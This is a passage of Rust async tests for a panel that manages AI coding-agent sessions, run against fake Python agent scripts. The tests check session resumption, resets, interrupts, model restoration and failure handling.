    assert!(!empty.contains("SHORT"), "{empty}");
    // A session that answered before replays its history and keeps the short prompt.
    let answered = ask_resumed("acp-with-history-1").await;
    assert!(!answered.contains("SYSTEM_RULE_READ_ONLY"), "{answered}");
    assert!(answered.contains("SHORT"), "{answered}");
    // An update about another session during the load is not this session's history.
    let foreign = ask_resumed("acp-foreign-replay-1").await;
    assert!(foreign.contains("SYSTEM_RULE_READ_ONLY"), "{foreign}");
    assert!(foreign.contains("FRESH"), "{foreign}");
}

fn acp_session_config(
    dir: &Path,
    shim: &Path,
    flags: &str,
    resume: Option<&str>,
) -> PanelSessionConfig {
    PanelSessionConfig {
        profile: AgentProfile {
            id: "agy-review".to_owned(),
            name: "ACP Review".to_owned(),
            command: format!("\"{}\" acp {flags}", shim.display()),
            output: OutputFormat::Acp,
            ..AgentProfile::default()
        },
        working_dir: dir.to_string_lossy().into_owned(),
        system_prompt: String::new(),
        resume_session_id: resume.map(str::to_owned),
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    }
}

fn drained<T>(rx: &mut mpsc::UnboundedReceiver<T>) -> Vec<T> {
    std::iter::from_fn(|| rx.try_recv().ok()).collect()
}

#[tokio::test]
async fn codex_never_hands_back_a_rejected_thread_when_its_replacement_fails_or_is_stopped() {
    let Some(python) = python_binary() else {
        return;
    };
    let codex_config = |dir: &Path, flag: &str| {
        let shim = write_shim(dir, "codex", &python, FAKE_CODEX_SCRIPT);
        PanelSessionConfig {
            profile: AgentProfile {
                id: "codex-reset".to_owned(),
                name: "Codex Reset".to_owned(),
                command: format!("\"{}\" -m {flag}", shim.display()),
                output: OutputFormat::Text,
                ..AgentProfile::default()
            },
            working_dir: dir.to_string_lossy().into_owned(),
            system_prompt: String::new(),
            resume_session_id: Some("expired-thread".to_owned()),
            model_override: None,
            mcp: None,
            mcp_config_directory: None,
        }
    };

    // The fresh thread replacing the rejected one fails to start: the old id is gone for good.
    let dir = tempfile::tempdir().unwrap();
    let mut session = PanelSession::start(codex_config(dir.path(), "fail-start-once"));
    let (tx, mut rx) = mpsc::unbounded_channel();
    let first = session.ask("q".to_owned(), "q".to_owned(), tx).await;
    assert!(
        matches!(
            first,
            PanelTurnOutcome::Failed {
                session_id: None,
                ..
            }
        ),
        "{first:?}"
    );
    assert!(drained(&mut rx).contains(&PanelSessionEvent::SessionReset));
    assert_eq!(session.session_id(), None);
    let (tx, _rx) = mpsc::unbounded_channel();
    let second = session.ask("q".to_owned(), "FRESH".to_owned(), tx).await;
    assert!(
        matches!(&second, PanelTurnOutcome::Completed { session_id: Some(id), .. } if id == "codex-thread-42"),
        "{second:?}"
    );
    let resumes = std::fs::read_to_string(dir.path().join("resume.log")).unwrap();
    assert_eq!(resumes.lines().collect::<Vec<_>>(), ["expired-thread"]);
    session.shutdown();

    // Stop while the replacement thread is being started: the old id is not handed back either.
    let dir = tempfile::tempdir().unwrap();
    let mut session = PanelSession::start(codex_config(dir.path(), "hang-start"));
    let interrupt = session.interrupt_handle();
    let marker_dir = dir.path().to_path_buf();
    let stopper = tokio::spawn(async move {
        wait_for_marker(&marker_dir, "codex-start-reached").await;
        interrupt.interrupt();
    });
    let (tx, _rx) = mpsc::unbounded_channel();
    let stopped = tokio::time::timeout(
        Duration::from_secs(20),
        session.ask("q".to_owned(), "q".to_owned(), tx),
    )
    .await
    .expect("Stop during setup must not hang");
    let _ = stopper.await;
    assert!(
        matches!(
            stopped,
            PanelTurnOutcome::Interrupted {
                session_id: None,
                ..
            }
        ),
        "{stopped:?}"
    );
    assert_eq!(session.session_id(), None);
    session.shutdown();
}

/// The text the panel shows of a question that fails, asked of the fake agent `name`.
async fn shown_text_of_failed_turn(
    python: &Path,
    name: &str,
    script: &str,
    output: OutputFormat,
    prompt: &str,
) -> String {
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), name, python, script);
    let mut session = PanelSession::start(PanelSessionConfig {
        profile: AgentProfile {
            id: format!("{name}-fails"),
            name: name.to_owned(),
            command: format!("\"{}\"", shim.display()),
            output,
            ..AgentProfile::default()
        },
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    });
    let (tx, mut rx) = mpsc::unbounded_channel();
    let outcome = tokio::time::timeout(
        Duration::from_secs(20),
        session.ask(prompt.to_owned(), prompt.to_owned(), tx),
    )
    .await
    .unwrap();
    assert!(
        matches!(outcome, PanelTurnOutcome::Failed { .. }),
        "{prompt}: {outcome:?}"
    );
    assert!(outcome.session_id().is_some(), "{name} {prompt}");
    session.shutdown();
    std::iter::from_fn(|| rx.try_recv().ok())
        .filter_map(|event| match event {
            PanelSessionEvent::TextDelta(text) => Some(text),
            _ => None,
        })
        .collect()
}

#[tokio::test]
async fn an_answer_sent_in_one_piece_is_shown_when_the_turn_fails() {
    let Some(python) = python_binary() else {
        return;
    };
    for (prompt, shown) in [
        ("ANSWER_THEN_FAIL", "Done answer."),
        ("ANSWER_THEN_FAIL EXIT", "Done answer."),
        ("ANSWER_THEN_FAIL STREAMED", "Looking.\n\nDone answer."),
    ] {
        let text = shown_text_of_failed_turn(
            &python,
            "codex",
            FAKE_CODEX_SCRIPT,
            OutputFormat::Text,
            prompt,
        )
        .await;
        assert_eq!(text, shown, "codex: {prompt}");
    }
    for prompt in ["ANSWER_THEN_FAIL", "ANSWER_THEN_FAIL EXIT"] {
        let text = shown_text_of_failed_turn(
            &python,
            "claude",
            FAKE_CLAUDE_SCRIPT,
            OutputFormat::ClaudeStreamJson,
            prompt,
        )
        .await;
        assert_eq!(text, "Done answer.", "claude: {prompt}");
    }
}

/// Ends the agent it stands before as soon as its folder has `end-now`.
const ENDS_ON_REQUEST: &str = r#"
import os, threading, time
def end_on_request():
    marker = os.path.join(os.path.dirname(os.path.abspath(__file__)), "end-now")
    while not os.path.exists(marker):
        time.sleep(0.02)
    os.remove(marker)
    os._exit(1)
threading.Thread(target=end_on_request, daemon=True).start()
"#;

#[tokio::test]
async fn an_agent_that_ended_between_two_questions_goes_on_with_its_session() {
    let Some(python) = python_binary() else {
        return;
    };
    for (name, script, arguments, output) in [
        (
            "claude",
            FAKE_CLAUDE_SCRIPT,
            "",
            OutputFormat::ClaudeStreamJson,
        ),
        ("codex", FAKE_CODEX_SCRIPT, "", OutputFormat::Text),
        ("agy", FAKE_ACP_SCRIPT, "acp", OutputFormat::Acp),
    ] {
        let dir = tempfile::tempdir().unwrap();
        let script = format!("{ENDS_ON_REQUEST}{script}");
        let shim = write_shim(dir.path(), name, &python, &script);
        let mut session = PanelSession::start(PanelSessionConfig {
            profile: AgentProfile {
                id: format!("{name}-ends"),
                name: name.to_owned(),
                command: format!("\"{}\" {arguments}", shim.display()),
                output,
                ..AgentProfile::default()
            },
            working_dir: dir.path().to_string_lossy().into_owned(),
            system_prompt: String::new(),
            resume_session_id: None,
            model_override: None,
            mcp: None,
            mcp_config_directory: None,
        });
        let mut sessions = Vec::new();
        for question in ["first", "second"] {
            let (tx, mut rx) = mpsc::unbounded_channel();
            let outcome = tokio::time::timeout(
                Duration::from_secs(20),
                session.ask(question.to_owned(), format!("fresh {question}"), tx),
            )
            .await
            .unwrap();
            let PanelTurnOutcome::Completed {
                final_text,
                session_id,
            } = outcome
            else {
                panic!("{name} {question}: {outcome:?}");
            };
            assert!(!drained(&mut rx).contains(&PanelSessionEvent::SessionReset));
            // The fake ACP agent does not repeat the question, but notes a session it loads.
            let resumed = match name {
                "agy" => dir.path().join("load.log").exists(),
                _ => !final_text.contains("fresh"),
            };
            assert_eq!(resumed, question == "second", "{name}: {final_text}");
            sessions.push(session_id.unwrap());
            if question == "first" {
                let marker = dir.path().join("end-now");
                std::fs::write(&marker, b"").unwrap();
                while marker.exists() {
                    tokio::time::sleep(Duration::from_millis(20)).await;
                }
                tokio::time::sleep(Duration::from_millis(500)).await;
            }
        }
        assert_eq!(sessions[0], sessions[1], "{name}");
        session.shutdown();
    }
}

#[tokio::test]
async fn codex_keeps_a_completed_final_answer_when_the_turn_is_stopped() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "codex", &python, FAKE_CODEX_SCRIPT);
    let mut session = PanelSession::start(PanelSessionConfig {
        profile: AgentProfile {
            id: "codex-final".to_owned(),
            name: "Codex Final".to_owned(),
            command: format!("\"{}\"", shim.display()),
            output: OutputFormat::Text,
            ..AgentProfile::default()
        },
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    });
    let interrupt = session.interrupt_handle();
    let (tx, mut rx) = mpsc::unbounded_channel();
    // The step after the final answer shows the answer was taken in.
    let stopper = tokio::spawn(async move {
        while let Some(event) = rx.recv().await {
            if matches!(event, PanelSessionEvent::Step(_)) {
                interrupt.interrupt();
                break;
            }
        }
    });
    let outcome = tokio::time::timeout(
        Duration::from_secs(20),
        session.ask(
            "FINAL_THEN_WAIT".to_owned(),
            "FINAL_THEN_WAIT".to_owned(),
            tx,
        ),
    )
    .await
    .unwrap();
    let _ = stopper.await;
    match outcome {
        PanelTurnOutcome::Interrupted { partial_text, .. } => {
            assert_eq!(partial_text, "Done answer.");
        }
        other => panic!("expected the stopped turn, got {other:?}"),
    }
    session.shutdown();
}

#[tokio::test]
async fn acp_saved_session_the_agent_cannot_reopen_is_forgotten_when_stopped_during_setup() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let mut session = PanelSession::start(acp_session_config(
        dir.path(),
        &shim,
        "--no-load --hang-new",
        Some("acp-old-1"),
    ));
    assert_eq!(session.session_id(), Some("acp-old-1"));
    let interrupt = session.interrupt_handle();
    let marker_dir = dir.path().to_path_buf();
    let stopper = tokio::spawn(async move {
        wait_for_marker(&marker_dir, "acp-new-reached").await;
        interrupt.interrupt();
    });
    let (tx, mut rx) = mpsc::unbounded_channel();
    let outcome = tokio::time::timeout(
        Duration::from_secs(20),
        session.ask("q".to_owned(), "q".to_owned(), tx),
    )
    .await
    .expect("Stop during setup must not hang");
    let _ = stopper.await;
    assert!(
        matches!(
            outcome,
            PanelTurnOutcome::Interrupted {
                session_id: None,
                ..
            }
        ),
        "{outcome:?}"
    );
    assert!(drained(&mut rx).contains(&PanelSessionEvent::SessionReset));
    assert_eq!(session.session_id(), None);
    session.shutdown();
}

#[tokio::test]
async fn acp_read_only_mode_offered_only_as_a_config_option_is_selected() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let mut session = PanelSession::start(acp_session_config(
        dir.path(),
        &shim,
        "--config-modes",
        None,
    ));
    let (tx, _rx) = mpsc::unbounded_channel();
    match session.ask("q".to_owned(), "q".to_owned(), tx).await {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert!(final_text.contains("mode=architect"), "{final_text}");
        }
        other => panic!("expected completion, got {other:?}"),
    }
    session.shutdown();
}

#[tokio::test]
async fn acp_model_is_picked_against_what_the_mode_switch_left() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    // A fresh session starts on gpt-5-mini, and the read-only mode moves it to another model.
    // The picked model is the one the session started on: it must be set again. So must the
    // default, which is what a fresh session starts on. The same when the session names its model
    // only in the older `models` field and the mode switch answers with a model option, and when
    // it reports the options with an update instead.
    for flags in [
        "--mode-reports-model",
        "--config-modes --mode-changes-model",
        "--config-modes --mode-changes-model --legacy-models",
    ] {
        for model_override in [Some("gpt-5-mini".to_owned()), None] {
            let mut config = acp_session_config(dir.path(), &shim, flags, None);
            config.model_override = model_override.clone();
            let mut session = PanelSession::start(config);
            let (tx, _rx) = mpsc::unbounded_channel();
            let asked = "ECHO_PROMPT".to_owned();
            match session.ask(asked.clone(), asked, tx).await {
                PanelTurnOutcome::Completed { final_text, .. } => {
                    assert!(
                        final_text.contains("model=gpt-5-mini"),
                        "{flags} {model_override:?}: {final_text}"
                    );
                }
                other => {
                    panic!("{flags} {model_override:?}: expected completion, got {other:?}")
                }
            }
            session.shutdown();
        }
    }
}

#[tokio::test]
async fn acp_default_model_is_restored_on_a_reopened_session_or_a_fresh_one_is_started() {
    let Some(python) = python_binary() else {
        return;
    };
    let ask_reopened = |flags: &'static str, saved: &'static str| {
        let python = python.clone();
        async move {
            // A new directory is a new command: nothing is known yet about its default model,
            // as after an app restart before model discovery ran.
            let dir = tempfile::tempdir().unwrap();
            let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
            let mut session =
                PanelSession::start(acp_session_config(dir.path(), &shim, flags, Some(saved)));
            let (tx, mut rx) = mpsc::unbounded_channel();
            let outcome = tokio::time::timeout(
                Duration::from_secs(30),
                session.ask(
                    "SHORT ECHO_PROMPT".to_owned(),
                    "FRESH ECHO_PROMPT".to_owned(),
                    tx,
                ),
            )
            .await
            .expect("startup must not hang");
            session.shutdown();
            (outcome, drained(&mut rx))
        }
    };

    // The reopened session comes back on another model: Default sets the default again.
    let (restored, _) = ask_reopened("--restores-model", "acp-with-history-1").await;
    match restored {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert!(
                final_text.contains("sid=acp-with-history-1"),
                "{final_text}"
            );
            assert!(final_text.contains("model=gpt-5-mini"), "{final_text}");
            assert!(final_text.contains("SHORT"), "{final_text}");
        }
        other => panic!("expected completion, got {other:?}"),
    }

    // The agent refuses to switch the reopened session: a fresh one starts on the default.
    let (refused, events) = ask_reopened("--restores-model --refuse-model", "acp-saved-2").await;
    assert!(
        events.contains(&PanelSessionEvent::SessionReset),
        "{events:?}"
    );
    match refused {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert!(final_text.contains("model=gpt-5-mini"), "{final_text}");
            assert!(final_text.contains("FRESH"), "{final_text}");
        }
        other => panic!("expected a fresh completion, got {other:?}"),
    }

    // The agent never says which model a fresh session starts with, or only a reopened one names
    // its model: what Default means is unknown, so a fresh session is started too.
    for flags in ["--unstated-model", "--no-models --restores-model"] {
        let (unknown, events) = ask_reopened(flags, "acp-with-history-4").await;
        assert!(
            events.contains(&PanelSessionEvent::SessionReset),
            "{flags}: {events:?}"
        );
        match unknown {
            PanelTurnOutcome::Completed { final_text, .. } => {
                assert!(final_text.contains("FRESH"), "{flags}: {final_text}");
            }
            other => panic!("{flags}: expected a fresh completion, got {other:?}"),
        }
    }

    // An agent without models has no other model to keep: its session is reopened.
    let (kept, events) = ask_reopened("--no-models", "acp-with-history-5").await;
    assert!(
        !events.contains(&PanelSessionEvent::SessionReset),
        "{events:?}"
    );
    match kept {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert!(
                final_text.contains("sid=acp-with-history-5"),
                "{final_text}"
            );
            assert!(final_text.contains("SHORT"), "{final_text}");
        }
        other => panic!("expected completion, got {other:?}"),
    }

    // Nor does the panel give such an agent a model: it offers none, and one it took in silence
    // could come back with a reopened session. The question fails and names the model.
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let mut config = acp_session_config(dir.path(), &shim, "--no-models", None);
    config.model_override = Some("another-model".to_owned());
    let mut session = PanelSession::start(config);
    let (tx, _rx) = mpsc::unbounded_channel();
    let unpicked = tokio::time::timeout(
        Duration::from_secs(30),
        session.ask(
            "SHORT ECHO_PROMPT".to_owned(),
            "FRESH ECHO_PROMPT".to_owned(),
            tx,
        ),
    )
    .await
    .expect("startup must not hang");
    session.shutdown();
    match unpicked {
        PanelTurnOutcome::Failed { message, .. } => {
            assert!(message.contains("another-model"), "{message}");
            assert!(message.contains("offers no models"), "{message}");
        }
        other => panic!("expected a refused model, got {other:?}"),
    }

    // The same for a session that is reopened before anything is known about the command, as
    // after a restart of the app: a reopened session need not repeat its models, so the agent is
    // asked first what a fresh one offers.
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let saved = Some("acp-with-history-6");
    let mut config = acp_session_config(dir.path(), &shim, "--no-models", saved);
    config.model_override = Some("another-model".to_owned());
    let mut session = PanelSession::start(config);
    let (tx, _rx) = mpsc::unbounded_channel();
    let unpicked = tokio::time::timeout(
        Duration::from_secs(30),
        session.ask(
            "SHORT ECHO_PROMPT".to_owned(),
            "FRESH ECHO_PROMPT".to_owned(),
            tx,
        ),
    )
    .await
    .expect("startup must not hang");
    session.shutdown();
    match unpicked {
        PanelTurnOutcome::Failed { message, .. } => {
            assert!(message.contains("offers no models"), "{message}");
        }
        other => panic!("expected a refused model, got {other:?}"),
    }

    // An agent that refuses the throwaway session is not failed for it: its session is reopened
    // and set to the model that was picked, as when nothing is asked first.
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let saved = Some("acp-with-history-7");
    let flags = "--restores-model --refuse-first-new";
    let mut config = acp_session_config(dir.path(), &shim, flags, saved);
    config.model_override = Some("gpt-5-mini".to_owned());
    let mut session = PanelSession::start(config);
    let (tx, _rx) = mpsc::unbounded_channel();
    let reopened = tokio::time::timeout(
        Duration::from_secs(30),
        session.ask(
            "SHORT ECHO_PROMPT".to_owned(),
            "FRESH ECHO_PROMPT".to_owned(),
            tx,
        ),
    )
    .await
    .expect("startup must not hang");
    session.shutdown();
    match reopened {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert!(
                final_text.contains("sid=acp-with-history-7"),
                "{final_text}"
            );
            assert!(final_text.contains("model=gpt-5-mini"), "{final_text}");
            assert!(final_text.contains("SHORT"), "{final_text}");
        }
        other => panic!("expected the reopened session, got {other:?}"),
    }
}

#[tokio::test]
async fn copilot_reopened_with_a_picked_model_does_not_take_it_for_the_default() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    // The panel passes only options of `copilot` on, so the script restores the model itself.
    let script = FAKE_ACP_SCRIPT.replace(r#""--restores-model" in sys.argv"#, "True");
    let shim = write_shim(dir.path(), "copilot", &python, &script);
    // Nothing is known about its default yet: the picked model is in its command line.
    for (picked, model) in [
        (Some("claude-sonnet-4.6"), "model=claude-sonnet-4.6"),
        (None, "model=gpt-5-mini"),
    ] {
        let mut config = acp_session_config(dir.path(), &shim, "", Some("acp-with-history-8"));
        config.model_override = picked.map(str::to_owned);
        let mut session = PanelSession::start(config);
        let (tx, _rx) = mpsc::unbounded_channel();
        let answered = tokio::time::timeout(
            Duration::from_secs(30),
            session.ask(
                "SHORT ECHO_PROMPT".to_owned(),
                "FRESH ECHO_PROMPT".to_owned(),
                tx,
            ),
        )
        .await
        .expect("startup must not hang");
        session.shutdown();
        match answered {
            PanelTurnOutcome::Completed { final_text, .. } => {
                assert!(
                    final_text.contains("sid=acp-with-history-8"),
                    "{final_text}"
                );
                assert!(final_text.contains(model), "{picked:?}: {final_text}");
            }
            other => panic!("{picked:?}: expected completion, got {other:?}"),
        }
    }
}

#[tokio::test]
async fn acp_session_lost_while_restoring_the_default_model_is_not_loaded_again() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let mut session = PanelSession::start(acp_session_config(
        dir.path(),
        &shim,
        "--restores-model --die-on-set-model",
        Some("acp-saved-3"),
    ));
    // The agent dies instead of switching the model: startup fails, it never reports a ready
    // session, and the saved one is given up.
    let (tx, mut rx) = mpsc::unbounded_channel();
    let died = session.ask("q".to_owned(), "q".to_owned(), tx).await;
    assert!(
        matches!(
            died,
            PanelTurnOutcome::Failed {
                session_id: None,
                ..
            }
        ),
        "{died:?}"
    );
    let events = drained(&mut rx);
    assert!(
        !events
            .iter()
            .any(|event| matches!(event, PanelSessionEvent::SessionReady(_))),
        "{events:?}"
    );
    assert!(events.contains(&PanelSessionEvent::SessionReset));
    // The next question starts fresh instead of failing the same way.
    let (tx, _rx) = mpsc::unbounded_channel();
    match session
        .ask("SHORT".to_owned(), "FRESH ECHO_PROMPT".to_owned(), tx)
        .await
    {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert!(final_text.contains("FRESH"), "{final_text}");
        }
        other => panic!("expected a fresh completion, got {other:?}"),
    }
    let loads = std::fs::read_to_string(dir.path().join("load.log")).unwrap();
    assert_eq!(loads.lines().collect::<Vec<_>>(), ["acp-saved-3"]);
    session.shutdown();
}

#[tokio::test]
async fn codex_default_model_is_restored_on_a_reopened_thread() {
    let Some(python) = python_binary() else {
        return;
    };
    let model_of = |flags: &'static str, config: &'static str, saved: Option<&'static str>| {
        let python = python.clone();
        async move {
            let dir = tempfile::tempdir().unwrap();
            // What the fixture answers to `config/read` and `model/list`.
            std::fs::write(dir.path().join(config), "").unwrap();
            let shim = write_shim(dir.path(), "codex", &python, FAKE_CODEX_SCRIPT);
            let mut session = PanelSession::start(PanelSessionConfig {
                profile: AgentProfile {
                    id: "codex-model".to_owned(),
                    name: "Codex Model".to_owned(),
                    command: format!("\"{}\" {flags}", shim.display()),
                    output: OutputFormat::Text,
                    ..AgentProfile::default()
                },
                working_dir: dir.path().to_string_lossy().into_owned(),
                system_prompt: String::new(),
                resume_session_id: saved.map(str::to_owned),
                model_override: None,
                mcp: None,
                mcp_config_directory: None,
            });
            let (tx, _rx) = mpsc::unbounded_channel();
            let outcome = session
                .ask("WHICH_MODEL".to_owned(), "WHICH_MODEL".to_owned(), tx)
                .await;
            session.shutdown();
            match outcome {
                PanelTurnOutcome::Completed { final_text, .. } => final_text,
                other => panic!("expected completion, got {other:?}"),
            }
        }
    };
    // The profile's own model comes first, then the user's Codex configuration, then the default
    // Codex lists: never the model the thread was last used with.
    let saved = Some("saved-thread");
    for (flags, config, resumed, expected) in [
        ("-m from-profile", "configured", saved, "from-profile"),
        ("", "configured", saved, "configured-default"),
        ("", "unconfigured", saved, "listed-default"),
        // A Codex that cannot say what its default is: a fresh thread starts on it.
        ("", "no-default-listed", saved, "codex-own-default"),
        // A fresh thread starts on the default by itself, and on the profile's model when named.
        ("", "configured", None, "codex-own-default"),
        ("--model=from-profile", "configured", None, "from-profile"),
    ] {
        assert_eq!(
            model_of(flags, config, resumed).await,
            expected,
            "{flags} {config}"
        );
    }
}

#[tokio::test]
async fn codex_panel_keeps_to_its_own_turn_and_needs_the_configuration() {
    let Some(python) = python_binary() else {
        return;
    };
    for readable in [true, false] {
        let dir = tempfile::tempdir().unwrap();
        if !readable {
            std::fs::write(dir.path().join("no-config-read"), "").unwrap();
        }
        let shim = write_shim(dir.path(), "codex", &python, FAKE_CODEX_SCRIPT);
        let mut session = PanelSession::start(PanelSessionConfig {
            profile: AgentProfile {
                id: "codex-own-turn".to_owned(),
                name: "Codex".to_owned(),
                command: format!("\"{}\"", shim.display()),
                output: OutputFormat::Text,
                ..AgentProfile::default()
            },
            working_dir: dir.path().to_string_lossy().into_owned(),
            system_prompt: String::new(),
            resume_session_id: None,
            model_override: None,
            mcp: None,
            mcp_config_directory: None,
        });
        let (tx, _rx) = mpsc::unbounded_channel();
        let outcome = session
            .ask("SUB_AGENT".to_owned(), "SUB_AGENT".to_owned(), tx)
            .await;
        session.shutdown();
        match outcome {
            PanelTurnOutcome::Completed { final_text, .. } if readable => {
                assert_eq!(final_text, "own answer");
            }
            // Without the configuration the user's own MCP servers cannot be switched off.
            PanelTurnOutcome::Failed { message, .. } if !readable => {
                assert!(message.contains("MCP servers"), "{message}");
            }
            other => panic!("readable={readable}: {other:?}"),
        }
    }
}

#[tokio::test]
async fn an_answer_over_the_frame_limit_fails_the_turn_instead_of_leaving_it_waiting() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let acp = acp_session_config(
        dir.path(),
        &write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT),
        "",
        None,
    );
    let codex_shim = write_shim(dir.path(), "codex", &python, FAKE_CODEX_SCRIPT);
    let mut codex = acp.clone();
    codex.profile.command = format!("\"{}\"", codex_shim.display());
    codex.profile.output = OutputFormat::Text;
    for config in [acp, codex] {
        let mut session = PanelSession::start(config);
        let (tx, _rx) = mpsc::unbounded_channel();
        let outcome = tokio::time::timeout(
            Duration::from_secs(30),
            session.ask(
                "OVERSIZED_FRAME".to_owned(),
                "OVERSIZED_FRAME".to_owned(),
                tx,
            ),
        )
        .await
        .expect("the turn must not wait for an answer it already threw away");
        match outcome {
            PanelTurnOutcome::Failed { message, .. } => {
                assert!(message.contains("larger than"), "{message}");
            }
            other => panic!("expected a failed turn, got {other:?}"),
        }
        session.shutdown();
    }
}

/// A one-shot CLI that cannot resume: it closes its output, waits to be released and then says so.
const FAILING_RESUME_SCRIPT: &str = r#"
import os, sys, time
here = os.path.dirname(os.path.abspath(__file__))
with open(os.path.join(here, "runs.log"), "a", encoding="utf-8") as fh:
    fh.write(("resume" if "--resume" in sys.argv else "fresh") + "\n")
if "--resume" in sys.argv:
    os.close(1)
    open(os.path.join(here, "output-closed"), "w").close()
    for _ in range(400):
        if os.path.exists(os.path.join(here, "release")):
            break
        time.sleep(0.05)
    sys.stderr.write("No conversation found with session ID: saved-1\n")
    sys.exit(1)
print("fresh answer")
"#;

#[tokio::test]
async fn a_question_stopped_while_its_resume_fails_is_not_asked_again() {
    let Some(python) = python_binary() else {
        return;
    };
    for stop in [true, false] {
        let dir = tempfile::tempdir().unwrap();
        let script = dir.path().join("cli.py");
        std::fs::write(&script, FAILING_RESUME_SCRIPT).unwrap();
        // Python itself, not a shim: a shell in between would hold the output open.
        let mut session = PanelSession::start(PanelSessionConfig {
            profile: AgentProfile {
                id: "cli".to_owned(),
                name: "CLI".to_owned(),
                command: format!(
                    "\"{}\" \"{}\" --session-id {{session_id}} {{prompt}}",
                    python.display(),
                    script.display()
                ),
                output: OutputFormat::Text,
                ..AgentProfile::default()
            },
            working_dir: dir.path().to_string_lossy().into_owned(),
            system_prompt: String::new(),
            resume_session_id: Some("saved-1".to_owned()),
            model_override: None,
            mcp: None,
            mcp_config_directory: None,
        });
        assert_eq!(session.protocol(), PanelProtocol::CliOneShot);
        let handle = session.interrupt_handle();
        let release = async {
            wait_for_marker(dir.path(), "output-closed").await;
            if stop {
                handle.interrupt();
            }
            std::fs::write(dir.path().join("release"), b"").unwrap();
        };
        let (tx, _rx) = mpsc::unbounded_channel();
        let (outcome, ()) = tokio::time::timeout(Duration::from_secs(40), async {
            tokio::join!(session.ask("q".to_owned(), "q".to_owned(), tx), release)
        })
        .await
        .expect("the turn ends");
        let runs = std::fs::read_to_string(dir.path().join("runs.log")).unwrap();
        let runs: Vec<&str> = runs.lines().collect();
        if stop {
            assert!(
                matches!(outcome, PanelTurnOutcome::Interrupted { .. }),
                "{outcome:?}"
            );
            assert_eq!(runs, ["resume"]);
        } else {
            // Without a Stop, the failed resume falls back to a fresh run.
            assert!(
                matches!(outcome, PanelTurnOutcome::Completed { .. }),
                "{outcome:?}"
            );
            assert_eq!(runs, ["resume", "fresh"]);
        }
        session.shutdown();
    }
}

/// A one-shot CLI that works on its first question until it is stopped, and answers when it
/// resumes the session of that one, or refuses to when the folder has `forgets`. With `fails` its
/// first question fails instead of waiting.
const STOPPED_FIRST_ANSWER_SCRIPT: &str = r#"
import os, sys, time
here = os.path.dirname(os.path.abspath(__file__))
flag = "--resume" if "--resume" in sys.argv else "--session-id"
with open(os.path.join(here, "runs.log"), "a", encoding="utf-8") as fh:
    fh.write(flag + " " + sys.argv[sys.argv.index(flag) + 1] + "\n")
if flag == "--resume" and os.path.exists(os.path.join(here, "forgets")):
    print("No conversation found with session ID: " + sys.argv[sys.argv.index(flag) + 1])
    sys.exit(1)
if flag == "--resume" or os.path.exists(os.path.join(here, "stopped")):
    print("next answer")
    sys.exit(0)
open(os.path.join(here, "stopped"), "w").close()
print("first words", flush=True)
if os.path.exists(os.path.join(here, "fails")):
    sys.exit("the network is gone")
time.sleep(60)
"#;

#[tokio::test]
async fn a_one_shot_cli_goes_on_with_the_session_of_a_first_answer_cut_short() {
    let Some(python) = python_binary() else {
        return;
    };
    for (forgets, fails) in [(false, false), (true, false), (false, true), (true, true)] {
        let dir = tempfile::tempdir().unwrap();
        let script = dir.path().join("cli.py");
        std::fs::write(&script, STOPPED_FIRST_ANSWER_SCRIPT).unwrap();
        for (name, wanted) in [("forgets", forgets), ("fails", fails)] {
            if wanted {
                std::fs::write(dir.path().join(name), b"").unwrap();
            }
        }
        let mut session = PanelSession::start(PanelSessionConfig {
            profile: AgentProfile {
                id: "cli".to_owned(),
                name: "CLI".to_owned(),
                command: format!(
                    "\"{}\" \"{}\" --session-id {{session_id}} {{prompt}}",
                    python.display(),
                    script.display()
                ),
                output: OutputFormat::Text,
                ..AgentProfile::default()
            },
            working_dir: dir.path().to_string_lossy().into_owned(),
            system_prompt: String::new(),
            resume_session_id: None,
            model_override: None,
            mcp: None,
            mcp_config_directory: None,
        });
        let handle = session.interrupt_handle();
        let (tx, mut events) = mpsc::unbounded_channel();
        let stop = async {
            while let Some(event) = events.recv().await {
                if matches!(event, PanelSessionEvent::TextDelta(_)) && !fails {
                    handle.interrupt();
                    break;
                }
            }
        };
        let long = Duration::from_secs(40);
        let (cut_short, ()) = tokio::time::timeout(long, async {
            tokio::join!(session.ask("q".to_owned(), "q".to_owned(), tx), stop)
        })
        .await
        .expect("the turn ends");
        let first_id = match cut_short {
            PanelTurnOutcome::Interrupted { session_id, .. } if !fails => session_id,
